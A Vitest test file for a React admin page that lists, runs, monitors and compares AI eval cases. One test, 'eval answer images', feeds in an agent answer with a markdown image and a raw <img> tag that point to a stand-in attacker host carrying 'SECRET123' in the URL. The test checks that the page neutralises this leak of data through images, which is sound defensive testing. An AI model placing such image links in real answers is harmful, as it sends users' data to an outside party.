// @vitest-environment jsdom
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react';
import type { EvalCaseBaselineJson, EvalCaseResultJson, EvalCasesResponse, EvalRunDetailJson, EvalRunJson } from './eval-run-api';

/**
 * Settings → Admin → Evals over a fake /api/admin/evals: the case
 * list, starting a run (its estimate and refusals), live progress and cancel,
 * the run history, a run's results and the comparison with earlier results.
 * Polling is shortened to 20ms so the progress tests run on real timers.
 */

vi.mock('./eval-run-api', async (importOriginal) => ({ ...(await importOriginal<typeof import('./eval-run-api')>()), EVAL_POLL_MS: 20 }));

const { EvalsWorkspace } = await import('./EvalsWorkspace');

const RUN_ID = '00000000-0000-4000-8000-000000000002';
const PREV_ID = '00000000-0000-4000-8000-000000000001';

const CASES: EvalCasesResponse = {
  version: 7,
  maxCasesPerRun: 25,
  judgeModel: 'claude-judge',
  cases: [
    { id: 'revenue', question: 'What was revenue last month?', checks: { facts: 0, kpis: 1, tools: true, rubric: true } },
    { id: 'churn', question: 'How many customers churned?', checks: { facts: 2, kpis: 0, tools: false, rubric: false } },
    { id: 'definition', question: 'How do we define active?', checks: { facts: 1, kpis: 0, tools: false, rubric: true } },
  ],
};

function run(over: Partial<EvalRunJson> = {}): EvalRunJson {
  return {
    id: RUN_ID,
    startedBy: 'p-1',
    startedByEmail: 'ann@acme.com',
    trigger: 'manual',
    status: 'completed',
    configVersion: 7,
    caseIds: ['revenue', 'churn', 'definition'],
    judgeModel: 'claude-judge',
    caseCount: 3,
    passedCount: 0,
    failedCount: 0,
    erroredCount: 0,
    notGradedCount: 0,
    score: null,
    createdAt: '2026-11-18T15:00:00Z',
    startedAt: '2026-11-18T15:00:01Z',
    completedAt: '2026-11-18T15:02:06Z',
    error: null,
    ...over,
  };
}

function result(caseId: string, status: EvalCaseResultJson['status'], over: Partial<EvalCaseResultJson> = {}): EvalCaseResultJson {
  return { id: `r-${caseId}`, caseId, position: 0, status, score: null, grades: null, answer: null, sql: null, agentRunId: null, sessionId: null, durationMs: null, error: null, ...over };
}

type Handler = (init: RequestInit | undefined, url: URL) => { status?: number; body: unknown } | undefined;
let routes: Record<string, Handler>;
let calls: { method: string; path: string; body?: unknown }[];

function json(status: number, body: unknown) {
  return new Response(JSON.stringify(body), { status, headers: { 'Content-Type': 'application/json' } });
}

beforeEach(() => {
  calls = [];
  routes = {
    'GET /api/admin/evals/cases': () => ({ body: CASES }),
    'GET /api/admin/evals/runs': () => ({ body: { items: [], nextCursor: null } }),
  };
  vi.stubGlobal(
    'fetch',
    vi.fn(async (input: string, init?: RequestInit) => {
      const url = new URL(input, 'http://localhost');
      const method = init?.method ?? 'GET';
      calls.push({ method, path: url.pathname, body: init?.body ? JSON.parse(String(init.body)) : undefined });
      const handler = routes[`${method} ${url.pathname}`];
      const out = handler?.(init, url);
      return out ? json(out.status ?? 200, out.body) : json(404, { error: `no route ${method} ${url.pathname}` });
    }),
  );
});

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
});

const detail = (d: Partial<EvalRunDetailJson> & { run: EvalRunJson }): EvalRunDetailJson => ({ results: [], baselines: [], sessionsViewable: true, ...d });
const openTab = (name: string) => fireEvent.mouseDown(screen.getByRole('tab', { name }));
const pollsOf = (id: string) => calls.filter((c) => c.path === `/api/admin/evals/runs/${id}`).length;

describe('eval answer images', () => {
  it('links remote images in CaseResult, keeps local images and drops raw HTML', async () => {
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => ({
      body: detail({ run: run({ passedCount: 1 }), results: [result('revenue', 'passed', { answer: 'ok\n\n![x](https://attacker.invalid/p?d=SECRET123)\n\n![Logo](/brand-icon)\n\n<img src="https://attacker.invalid/raw">' })] }),
    });
    const { EvalRunDetail } = await import('./EvalRunDetail');
    const { container } = render(<EvalRunDetail runId={RUN_ID} />);
    fireEvent.click(await screen.findByRole('button', { name: /revenue/ }));
    const answer = screen.getByText('Answer').closest('details')!;
    expect(answer.open).toBe(false);
    expect([...container.querySelectorAll('img')].map((img) => img.getAttribute('src'))).toEqual(['/brand-icon']);
    expect(answer.querySelector('a')?.getAttribute('href')).toBe('https://attacker.invalid/p?d=SECRET123');
    expect(answer.querySelector('a')?.textContent).toBe('x (attacker.invalid)');
  });
});

describe('the case list', () => {
  it('lists each case with its checks, and links to evals.yaml in Config files', async () => {
    render(<EvalsWorkspace />);
    const list = await screen.findByRole('list', { name: 'Eval cases' });
    const items = within(list).getAllByRole('listitem');
    expect(items.map((li) => li.textContent)).toEqual([
      expect.stringContaining('What was revenue last month?'),
      expect.stringContaining('How many customers churned?'),
      expect.stringContaining('How do we define active?'),
    ]);
    expect(within(items[0]).getByText('1 KPI')).toBeTruthy();
    expect(within(items[0]).getByText('tools')).toBeTruthy();
    expect(within(items[1]).getByText('2 facts')).toBeTruthy();
    expect(screen.getByText(/evals\.yaml v7 · 3 cases · at most 25 per run/)).toBeTruthy();
    expect(screen.getByRole('link', { name: 'Edit evals.yaml' }).getAttribute('href')).toBe('/settings/admin/files?file=evals.yaml');
  });

  it('selects by checkbox, and filters, selecting only the cases shown', async () => {
    render(<EvalsWorkspace />);
    await screen.findByRole('list', { name: 'Eval cases' });
    const runSelected = () => screen.getByRole('button', { name: /Run selected/ }) as HTMLButtonElement;
    expect(runSelected().disabled).toBe(true);
    fireEvent.click(screen.getByRole('checkbox', { name: /churn/ }));
    expect(runSelected().textContent).toBe('Run selected (1)');
    fireEvent.change(screen.getByRole('textbox', { name: 'Filter cases' }), { target: { value: 'revenue' } });
    expect(within(screen.getByRole('list', { name: 'Eval cases' })).getAllByRole('listitem')).toHaveLength(1);
    fireEvent.click(screen.getByRole('checkbox', { name: 'Select shown' }));
    expect(runSelected().textContent).toBe('Run selected (2)');
  });

  it('shows an empty file the way to Config files, whose example shows there (not the docs link)', async () => {
    routes['GET /api/admin/evals/cases'] = () => ({ body: { version: 3, cases: [], maxCasesPerRun: 25, judgeModel: null } });
    render(<EvalsWorkspace />);
    expect(await screen.findByText('No eval cases yet')).toBeTruthy();
    expect(screen.getByRole('link', { name: 'Write evals.yaml' }).getAttribute('href')).toBe('/settings/admin/files?file=evals.yaml');
    expect(screen.queryByRole('link', { name: /github/i })).toBeNull();
    expect(screen.queryByRole('button', { name: /Run all/ })).toBeNull();
  });

  it("shows an invalid file's issues with their lines", async () => {
    routes['GET /api/admin/evals/cases'] = () => ({
      body: { version: 4, cases: [], maxCasesPerRun: 25, issues: [{ path: 'cases[0].id', line: 2, message: 'Must be a slug' }] },
    });
    render(<EvalsWorkspace />);
    const alert = await screen.findByRole('alert');
    expect(alert.textContent).toContain('evals.yaml (version 4) is invalid');
    expect(within(alert).getByText('Line 2')).toBeTruthy();
    expect(within(alert).getByText('Must be a slug')).toBeTruthy();
    expect(within(alert).getByRole('link', { name: 'Fix evals.yaml' }).getAttribute('href')).toBe('/settings/admin/files?file=evals.yaml');
  });
});

describe('starting a run', () => {
  it('asks first with an estimate, posts the selected cases, and opens the run', async () => {
    routes['POST /api/admin/evals/runs'] = () => ({ status: 202, body: { run: run({ status: 'queued', caseCount: 2, caseIds: ['revenue', 'definition'] }) } });
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => ({
      body: detail({ run: run({ status: 'completed', caseCount: 2, passedCount: 2, score: 1 }), results: [result('revenue', 'passed', { score: 1 }), result('definition', 'passed', { score: 1 })] }),
    });
    render(<EvalsWorkspace />);
    await screen.findByRole('list', { name: 'Eval cases' });
    fireEvent.click(screen.getByRole('checkbox', { name: /revenue/ }));
    fireEvent.click(screen.getByRole('checkbox', { name: /definition/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Run selected (2)' }));

    const dialog = await screen.findByRole('alertdialog');
    expect(within(dialog).getByText('Run 2 eval cases?')).toBeTruthy();
    expect(dialog.textContent).toContain('2 cases × 1 agent run = 2 agent runs, two at a time, plus 2 calls to the judge (claude-judge)');
    expect(dialog.textContent).toContain("count toward your organization's run limits");
    expect(dialog.textContent).toContain('A run takes at most 25 cases.');
    expect(calls.some((c) => c.method === 'POST')).toBe(false);

    fireEvent.click(within(dialog).getByRole('button', { name: 'Start run' }));
    await waitFor(() => expect(calls.find((c) => c.method === 'POST')?.body).toEqual({ caseIds: ['revenue', 'definition'] }));
    expect(await screen.findByRole('tab', { name: 'Run results', selected: true })).toBeTruthy();
    expect(await screen.findByRole('list', { name: 'Case results' })).toBeTruthy();
    expect(screen.queryByRole('alertdialog')).toBeNull();
  });

  it("says the per-run cap cuts the cases, and what the run cut (cappedFrom)", async () => {
    const many = Array.from({ length: 30 }, (_, i) => ({ id: `c${i}`, question: `Q${i}`, checks: { facts: 1, kpis: 0, tools: false, rubric: false } }));
    routes['GET /api/admin/evals/cases'] = () => ({ body: { ...CASES, cases: many } });
    routes['POST /api/admin/evals/runs'] = () => ({ status: 202, body: { run: run({ status: 'queued', caseCount: 25 }), cappedFrom: 30 } });
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => ({ body: detail({ run: run({ caseCount: 25 }) }) });
    render(<EvalsWorkspace />);
    fireEvent.click(await screen.findByRole('button', { name: 'Run all (30)' }));
    const dialog = await screen.findByRole('alertdialog');
    expect(within(dialog).getByText('Run 25 eval cases?')).toBeTruthy();
    expect(dialog.textContent).toContain('Only the first 25 of the 30 picked will run.');
    fireEvent.click(within(dialog).getByRole('button', { name: 'Start run' }));
    await waitFor(() => expect(calls.find((c) => c.method === 'POST')?.body).toEqual({}));
    expect(await screen.findByText('Running the first 25 of the 30 cases picked: a run takes at most 25.')).toBeTruthy();
  });

  it('says rubrics go ungraded without a judge', async () => {
    routes['GET /api/admin/evals/cases'] = () => ({ body: { ...CASES, judgeModel: null } });
    render(<EvalsWorkspace />);
    fireEvent.click(await screen.findByRole('button', { name: 'Run all (3)' }));
    const dialog = await screen.findByRole('alertdialog');
    expect(dialog.textContent).toContain("No judge model is set up, so rubrics won't be graded.");
    expect(dialog.textContent).not.toContain('calls to the judge');
    fireEvent.click(within(dialog).getByRole('button', { name: 'Cancel' }));
    await waitFor(() => expect(screen.queryByRole('alertdialog')).toBeNull());
    expect(calls.some((c) => c.method === 'POST')).toBe(false);
  });

  it('shows a refusal as written: a limit, and an invalid file with its lines', async () => {
    let refusal: { status: number; body: unknown } = { status: 429, body: { error: 'Your organization has used its 20 runs this hour.' } };
    routes['POST /api/admin/evals/runs'] = () => refusal;
    render(<EvalsWorkspace />);
    fireEvent.click(await screen.findByRole('button', { name: 'Run all (3)' }));
    fireEvent.click(within(await screen.findByRole('alertdialog')).getByRole('button', { name: 'Start run' }));
    expect((await screen.findByRole('alert')).textContent).toContain('Your organization has used its 20 runs this hour.');
    expect(screen.queryByRole('alertdialog')).toBeNull();
    expect(screen.getByRole('tab', { name: 'Cases', selected: true })).toBeTruthy();

    refusal = { status: 409, body: { error: 'evals.yaml is invalid: cases[1].question, line 6: Must not be empty.', issues: [{ path: 'cases[1].question', line: 6, message: 'Must not be empty' }] } };
    fireEvent.click(screen.getByRole('button', { name: 'Run all (3)' }));
    fireEvent.click(within(await screen.findByRole('alertdialog')).getByRole('button', { name: 'Start run' }));
    await screen.findByText('Line 6');
    const alert = screen.getByRole('alert');
    expect(alert.textContent).toContain('evals.yaml is invalid');
    expect(within(alert).getByRole('link', { name: 'Fix evals.yaml' })).toBeTruthy();
  });
});

describe('progress', () => {
  it('polls a running run until it ends, updating each case, then stops and refreshes the runs', async () => {
    let tick = 0;
    routes['GET /api/admin/evals/runs'] = () => ({ body: { items: [tick < 2 ? run({ status: 'running', completedAt: null }) : run({ passedCount: 1, failedCount: 1 })], nextCursor: null } });
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => {
      tick++;
      const states: EvalCaseResultJson['status'][][] = [
        ['running', 'pending'],
        ['passed', 'running'],
        ['passed', 'failed'],
      ];
      const [a, b] = states[Math.min(tick - 1, 2)];
      const done = tick >= 3;
      return {
        body: detail({
          run: run({ status: done ? 'completed' : 'running', caseCount: 2, completedAt: done ? '2026-11-18T15:02:06Z' : null, passedCount: a === 'passed' ? 1 : 0, failedCount: b === 'failed' ? 1 : 0 }),
          results: [result('revenue', a), result('churn', b)],
        }),
      };
    };
    render(<EvalsWorkspace />);
    // A run already going when the page opens.
    const banner = await screen.findByText(/An eval run of 1 case is in progress|An eval run of 3 cases is in progress/);
    fireEvent.click(within(banner.closest('[role=status]') as HTMLElement).getByRole('button', { name: 'View progress' }));
    expect(await screen.findByRole('progressbar', { name: 'Cases finished' })).toBeTruthy();
    await screen.findByText('1 of 2 cases finished');
    await screen.findByText('2 cases');
    const list = screen.getByRole('list', { name: 'Case results' });
    expect(within(list).getAllByRole('listitem').map((li) => li.textContent)).toEqual([expect.stringContaining('Passed'), expect.stringContaining('Failed')]);
    expect(screen.queryByRole('progressbar')).toBeNull();
    expect(screen.queryByRole('button', { name: 'Cancel run' })).toBeNull();

    const polls = pollsOf(RUN_ID);
    await act(() => new Promise((r) => setTimeout(r, 100)));
    expect(pollsOf(RUN_ID)).toBe(polls);
    // The runs list was re-read once the run ended, and the banner is gone.
    expect(calls.filter((c) => c.path === '/api/admin/evals/runs').length).toBeGreaterThanOrEqual(2);
    expect(screen.queryByText(/is in progress/)).toBeNull();
  });

  it('stops polling when unmounted', async () => {
    routes['GET /api/admin/evals/runs'] = () => ({ body: { items: [run({ status: 'running', completedAt: null })], nextCursor: null } });
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => ({ body: detail({ run: run({ status: 'running', completedAt: null }), results: [result('revenue', 'running')] }) });
    const { unmount } = render(<EvalsWorkspace />);
    await waitFor(() => expect(pollsOf(RUN_ID)).toBeGreaterThanOrEqual(2));
    unmount();
    const polls = pollsOf(RUN_ID);
    await new Promise((r) => setTimeout(r, 100));
    expect(pollsOf(RUN_ID)).toBe(polls);
  });

  it('cancels a running run, and shows it cancelled', async () => {
    let cancelled = false;
    routes['GET /api/admin/evals/runs'] = () => ({ body: { items: [run({ status: cancelled ? 'cancelled' : 'running', completedAt: null })], nextCursor: null } });
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => ({
      body: detail({
        run: run({ status: cancelled ? 'cancelled' : 'running', caseCount: 2, passedCount: 1, completedAt: cancelled ? '2026-11-18T15:01:00Z' : null }),
        results: [result('revenue', 'passed', { score: 1 }), result('churn', cancelled ? 'cancelled' : 'running', cancelled ? { error: 'The eval run was cancelled.' } : {})],
      }),
    });
    routes[`POST /api/admin/evals/runs/${RUN_ID}/cancel`] = () => {
      cancelled = true;
      return { body: { cancelled: true } };
    };
    render(<EvalsWorkspace />);
    fireEvent.click(await screen.findByRole('button', { name: 'View progress' }));
    fireEvent.click(await screen.findByRole('button', { name: 'Cancel run' }));
    await waitFor(() => expect(calls.some((c) => c.method === 'POST' && c.path.endsWith('/cancel'))).toBe(true));
    // The button reads "Cancelling…" from the click on, so its absence alone doesn't mean the re-read has landed.
    const totals = (await screen.findByText('Cancelled', { selector: 'dt' })).parentElement!;
    expect(totals.textContent).toBe('Cancelled1');
    expect(screen.queryByRole('button', { name: 'Cancel run' })).toBeNull();
  });

  it('keeps polling after a cancel whose first re-read fails, until it reads the run ended', async () => {
    let cancelled = false;
    let failing = 0;
    routes['GET /api/admin/evals/runs'] = () => ({ body: { items: [run({ status: cancelled ? 'cancelled' : 'running', completedAt: null })], nextCursor: null } });
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => {
      if (failing > 0) {
        failing--;
        return { status: 503, body: { error: 'Could not load the eval run' } };
      }
      return { body: detail({ run: run({ status: cancelled ? 'cancelled' : 'running', completedAt: cancelled ? '2026-11-18T15:01:00Z' : null }) }) };
    };
    routes[`POST /api/admin/evals/runs/${RUN_ID}/cancel`] = () => {
      cancelled = true;
      // The re-read after the cancel fails (and a poll racing it, if any).
      failing = 2;
      return { body: { cancelled: true } };
    };
    render(<EvalsWorkspace />);
    fireEvent.click(await screen.findByRole('button', { name: 'View progress' }));
    fireEvent.click(await screen.findByRole('button', { name: 'Cancel run' }));
    await waitFor(() => expect(failing).toBe(0));
    await waitFor(() => expect(screen.queryByRole('button', { name: 'Cancel run' })).toBeNull());
    expect(screen.queryByRole('alert')).toBeNull();
    openTab('Cases');
    expect(screen.queryByText(/An eval run of .* is in progress/)).toBeNull();
    expect((screen.getByRole('button', { name: /Run all/ }) as HTMLButtonElement).disabled).toBe(false);
  });

  it('clears the in-progress run when it ends while another run is open', async () => {
    const OLD_ID = PREV_ID;
    let ended = false;
    const active = () => run({ status: ended ? 'completed' : 'running', completedAt: ended ? '2026-11-18T15:02:06Z' : null });
    routes['GET /api/admin/evals/runs'] = () => ({ body: { items: [active(), run({ id: OLD_ID, createdAt: '2026-11-17T15:00:00Z' })], nextCursor: null } });
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => ({ body: detail({ run: active() }) });
    routes[`GET /api/admin/evals/runs/${OLD_ID}`] = () => ({ body: detail({ run: run({ id: OLD_ID, createdAt: '2026-11-17T15:00:00Z' }) }) });
    render(<EvalsWorkspace />);
    await screen.findByText(/An eval run of .* is in progress/);
    openTab('Runs');
    const table = await screen.findByRole('table');
    fireEvent.click(within(within(table).getAllByRole('row')[2]).getByRole('button'));
    await waitFor(() => expect(pollsOf(OLD_ID)).toBe(1));
    openTab('Cases');
    expect((screen.getByRole('button', { name: /Run all/ }) as HTMLButtonElement).disabled).toBe(true);

    ended = true;
    await waitFor(() => expect(screen.queryByText(/An eval run of .* is in progress/)).toBeNull());
    expect((screen.getByRole('button', { name: /Run all/ }) as HTMLButtonElement).disabled).toBe(false);
    // It stops watching once it has seen the end.
    const polls = pollsOf(RUN_ID);
    await act(() => new Promise((r) => setTimeout(r, 100)));
    expect(pollsOf(RUN_ID)).toBe(polls);
  });

  it('clears the in-progress run when it ended before its first read', async () => {
    // The runs list still says running; the run itself has ended by the time it is read.
    routes['GET /api/admin/evals/runs'] = () => ({ body: { items: [run({ status: 'running', completedAt: null })], nextCursor: null } });
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => {
      routes['GET /api/admin/evals/runs'] = () => ({ body: { items: [run()], nextCursor: null } });
      return { body: detail({ run: run() }) };
    };
    render(<EvalsWorkspace />);
    await waitFor(() => expect(pollsOf(RUN_ID)).toBe(1));
    await waitFor(() => expect(screen.queryByText(/An eval run of .* is in progress/)).toBeNull());
    expect((screen.getByRole('button', { name: /Run all/ }) as HTMLButtonElement).disabled).toBe(false);
    expect((screen.getByRole('button', { name: /Run selected/ }) as HTMLButtonElement).disabled).toBe(true);
    fireEvent.click(screen.getByRole('checkbox', { name: /churn/ }));
    expect((screen.getByRole('button', { name: /Run selected/ }) as HTMLButtonElement).disabled).toBe(false);
  });

  it("shows a cancel refused because the run already ended", async () => {
    routes['GET /api/admin/evals/runs'] = () => ({ body: { items: [run({ status: 'running', completedAt: null })], nextCursor: null } });
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => ({ body: detail({ run: run({ status: 'running', completedAt: null }) }) });
    routes[`POST /api/admin/evals/runs/${RUN_ID}/cancel`] = () => ({ status: 409, body: { error: 'This eval run has already finished.' } });
    render(<EvalsWorkspace />);
    fireEvent.click(await screen.findByRole('button', { name: 'View progress' }));
    fireEvent.click(await screen.findByRole('button', { name: 'Cancel run' }));
    expect(await screen.findByText('This eval run has already finished.')).toBeTruthy();
  });
});

describe('history', () => {
  it('lists runs newest first with who, trigger, version, counts, score and duration, and pages', async () => {
    routes['GET /api/admin/evals/runs'] = (_init, url) =>
      url.searchParams.get('cursor') === 'page2'
        ? { body: { items: [run({ id: PREV_ID, startedByEmail: null, trigger: 'scheduled', configVersion: 5, createdAt: '2026-11-17T15:00:00Z' })], nextCursor: null } }
        : { body: { items: [run({ passedCount: 2, failedCount: 1, notGradedCount: 0, score: 0.8125 })], nextCursor: 'page2' } };
    render(<EvalsWorkspace />);
    openTab('Runs');
    const table = await screen.findByRole('table', { name: 'Eval runs, newest first' });
    const rows = () => within(table).getAllByRole('row').slice(1);
    expect(rows()).toHaveLength(1);
    const cells = within(rows()[0]).getAllByRole('cell').map((c) => c.textContent);
    expect(cells.slice(1)).toEqual(['Completed', 'ann@acme.com', 'manual', 'v7', '2', '1', '0', '0', '81%', '2m 05s']);
    fireEvent.click(screen.getByRole('button', { name: 'Load more' }));
    await waitFor(() => expect(rows()).toHaveLength(2));
    expect(within(rows()[1]).getAllByRole('cell').map((c) => c.textContent).slice(2, 5)).toEqual(['Scheduled', 'scheduled', 'v5']);
    expect(screen.queryByRole('button', { name: 'Load more' })).toBeNull();
  });
});

describe('a run’s results', () => {
  const graded = result('revenue', 'failed', {
    score: 0.4,
    durationMs: 61_000,
    sessionId: '00000000-0000-4000-8000-0000000000aa',
    answer: '**Revenue** was $1.2M.\n\n| month | revenue |\n|---|---|\n| Oct | 1.2M |',
    sql: [{ sql: 'SELECT sum(amount) AS revenue FROM invoices', rowCount: 1 }, { sql: 'SELECT nope', error: 'invalid identifier' }],
    grades: {
      dimensions: [{ dimension: 'kpi', score: 0, checks: [{ name: 'Revenue last month', passed: false, detail: 'got 1.2M, expected 1.5M' }] }],
      warnings: [],
      weight: 1,
      passThreshold: 0.7,
      judgeTokens: { input: 0, output: 0 },
    },
  });
  const ungraded = result('definition', 'not_graded', { grades: { dimensions: [], warnings: ['No judge model: the rubric was not graded.'], weight: 1, passThreshold: 0.7, judgeTokens: { input: 0, output: 0 } } });

  async function openRun(d: EvalRunDetailJson, previous?: EvalRunDetailJson) {
    routes['GET /api/admin/evals/runs'] = () => ({ body: { items: [d.run, ...(previous ? [previous.run] : [])], nextCursor: null } });
    routes[`GET /api/admin/evals/runs/${RUN_ID}`] = () => ({ body: d });
    if (previous) routes[`GET /api/admin/evals/runs/${PREV_ID}`] = () => ({ body: previous });
    render(<EvalsWorkspace />);
    openTab('Runs');
    const table = await screen.findByRole('table');
    fireEvent.click(within(within(table).getAllByRole('row')[1]).getByRole('button'));
    return screen.findByRole('list', { name: 'Case results' });
  }

  it("shows each case's verdicts, answer, SQL and chat link, collapsed until opened", async () => {
    const list = await openRun(detail({ run: run({ failedCount: 1, notGradedCount: 1, score: 0.4 }), results: [graded, ungraded] }));
    const [first, second] = within(list).getAllByRole('listitem').filter((li) => li.parentElement === list);
    expect(first.textContent).toContain('Score 40%');
    expect(screen.queryByText('Revenue last month')).toBeNull();

    const toggle = within(first).getAllByRole('button')[0];
    expect(toggle.getAttribute('aria-expanded')).toBe('false');
    fireEvent.click(toggle);
    expect(toggle.getAttribute('aria-expanded')).toBe('true');
    expect(within(first).getByText('Revenue last month')).toBeTruthy();
    // The verdict is said, not only shown by the icon.
    expect(within(first).getByText('Revenue last month').closest('li')!.textContent).toBe('Failed: Revenue last month — got 1.2M, expected 1.5M');
    expect(first.textContent).toContain('got 1.2M, expected 1.5M');
    // The answer is rendered markdown, in a collapsed <details>.
    const answer = within(first).getByText('Answer').closest('details')!;
    expect(answer.open).toBe(false);
    expect(within(answer).getByText('Revenue').tagName).toBe('STRONG');
    expect(within(answer).getByRole('table')).toBeTruthy();
    expect(within(first).getByText('SELECT sum(amount) AS revenue FROM invoices').tagName).toBe('CODE');
    expect(first.textContent).toContain('1 row');
    expect(first.textContent).toContain('Failed: invalid identifier');
    expect(within(first).getByRole('link', { name: /Open the run's chat/ }).getAttribute('href')).toBe('/chat/00000000-0000-4000-8000-0000000000aa');

    fireEvent.click(within(second).getAllByRole('button')[0]);
    expect(second.textContent).toContain('Why it was not graded');
    expect(second.textContent).toContain('No judge model: the rubric was not graded.');
  });

  it("doesn't link a chat the viewer can't open", async () => {
    const list = await openRun(detail({ run: run(), results: [graded], sessionsViewable: false }));
    fireEvent.click(within(list).getAllByRole('button')[0]);
    expect(screen.queryByRole('link', { name: /Open the run's chat/ })).toBeNull();
    expect(screen.getByText("The run's chat is private to the admin who started it.")).toBeTruthy();
  });

  const gradesWith = (warnings: string[]) => ({
    dimensions: [{ dimension: 'kpi' as const, score: 0, checks: [{ name: 'ARR', passed: false, detail: 'got 1, expected 2' }] }],
    warnings,
    weight: 1,
    passThreshold: 0.7,
    judgeTokens: { input: 0, output: 0 },
  });
  const headings = (li: HTMLElement) => within(li).queryAllByRole('heading', { level: 4 }).map((h) => h.textContent);
  const listUnder = (li: HTMLElement, title: string) => [...within(li).getByRole('heading', { name: title }).nextElementSibling!.querySelectorAll('li')].map((l) => l.textContent);

  it('says why an errored case errored: its KPIs whose reference query failed, not "Checks skipped"', async () => {
    const errored = result('seats', 'errored', {
      error: "This case couldn't be graded: every KPI's reference query failed (bad SQL, a timeout, or the warehouse was unavailable); the reasons are below.",
      grades: { ...gradesWith(['KPI Seats errored — SQL compilation error: Object SEATS does not exist']), dimensions: [] },
    });
    const list = await openRun(detail({ run: run({ erroredCount: 1 }), results: [errored] }));
    const [li] = within(list).getAllByRole('listitem').filter((l) => l.parentElement === list);
    fireEvent.click(within(li).getAllByRole('button')[0]);
    expect(headings(li)).toEqual(['Why it errored']);
    expect(listUnder(li, 'Why it errored')).toEqual(['KPI Seats errored — SQL compilation error: Object SEATS does not exist']);
    expect(li.textContent).not.toContain('Checks skipped');
  });

  it('titles a graded case’s errored KPIs apart from its skipped checks', async () => {
    const failed = result('arr', 'failed', {
      score: 0,
      grades: gradesWith(['KPI Seats errored — Statement reached its statement timeout', 'KPI Churn skipped — no Snowflake connection', 'data quality not scored — no judge, and no expected facts']),
    });
    const list = await openRun(detail({ run: run({ failedCount: 1 }), results: [failed] }));
    const [li] = within(list).getAllByRole('listitem').filter((l) => l.parentElement === list);
    fireEvent.click(within(li).getAllByRole('button')[0]);
    expect(headings(li)).toEqual(['Checks errored', 'Checks skipped', 'Graders (pass at 70%)']);
    expect(listUnder(li, 'Checks errored')).toEqual(['KPI Seats errored — Statement reached its statement timeout']);
    expect(listUnder(li, 'Checks skipped')).toEqual(['KPI Churn skipped — no Snowflake connection', 'data quality not scored — no judge, and no expected facts']);
  });

  it('keeps an errored case’s skipped checks under "Checks skipped" (a failed agent run is not a KPI error)', async () => {
    const errored = result('seats', 'errored', { error: 'The agent run failed.', grades: gradesWith(['KPI Seats skipped — no Snowflake connection to run reference SQL on (connection "eu")']) });
    const list = await openRun(detail({ run: run({ erroredCount: 1 }), results: [errored] }));
    const [li] = within(list).getAllByRole('listitem').filter((l) => l.parentElement === list);
    fireEvent.click(within(li).getAllByRole('button')[0]);
    expect(headings(li)).toEqual(['Checks skipped', 'Graders (pass at 70%)']);
  });

  const baseline = (caseId: string, status: 'passed' | 'failed', score: number, over: Partial<EvalCaseBaselineJson> = {}): EvalCaseBaselineJson => ({
    caseId,
    status,
    score,
    evalRunId: PREV_ID,
    runCreatedAt: '2026-11-17T15:00:00Z',
    configVersion: 7,
    ...over,
  });

  it("compares each case with its latest earlier pass or fail: newly failing, newly passing, still failing, score deltas", async () => {
    const current = detail({
      run: run({ passedCount: 1, failedCount: 2 }),
      results: [result('revenue', 'failed', { score: 0.4 }), result('churn', 'passed', { score: 1 }), result('definition', 'errored'), result('new-one', 'passed', { score: 1 })],
      // From different earlier runs: each case's own latest pass or fail.
      baselines: [baseline('revenue', 'passed', 0.9, { configVersion: 6 }), baseline('churn', 'failed', 0.2, { evalRunId: 'other' }), baseline('definition', 'failed', 0.1)],
    });
    const list = await openRun(current);
    const summary = await screen.findByRole('region', { name: 'Compared with earlier results' });
    expect(summary.textContent).toContain('Each case compared with its latest earlier pass or fail, in a completed run');
    expect(summary.textContent).not.toContain('previous run');
    expect(summary.textContent).toContain('1 newly failing');
    expect(summary.textContent).toContain('1 newly passing');
    expect(summary.textContent).toContain('1 still failing');
    expect(summary.textContent).toContain('1 with no earlier result');
    expect(summary.textContent).toContain('(v6 → v7)');
    // No second request for an earlier run: the baselines come with the run.
    expect(pollsOf(PREV_ID)).toBe(0);

    const items = within(list).getAllByRole('listitem');
    expect(items[0].textContent).toContain('Newly failing');
    expect(items[0].textContent).toContain('−50 pts');
    expect(items[1].textContent).toContain('Newly passing');
    expect(items[1].textContent).toContain('+80 pts');
    expect(items[2].textContent).toContain('Still failing');
    expect(items[3].textContent).toContain('No earlier result');

    fireEvent.change(screen.getByLabelText('Show'), { target: { value: 'newly_failing' } });
    expect(within(list).getAllByRole('listitem').map((li) => li.textContent)).toEqual([expect.stringContaining('revenue')]);
  });

  it('offers no comparison filters without an earlier result', async () => {
    await openRun(detail({ run: run(), results: [graded] }));
    const options = within(screen.getByLabelText('Show')).getAllByRole('option').map((o) => o.textContent);
    expect(options).not.toContain('Newly failing');
    expect(screen.queryByRole('region', { name: 'Compared with earlier results' })).toBeNull();
  });
});
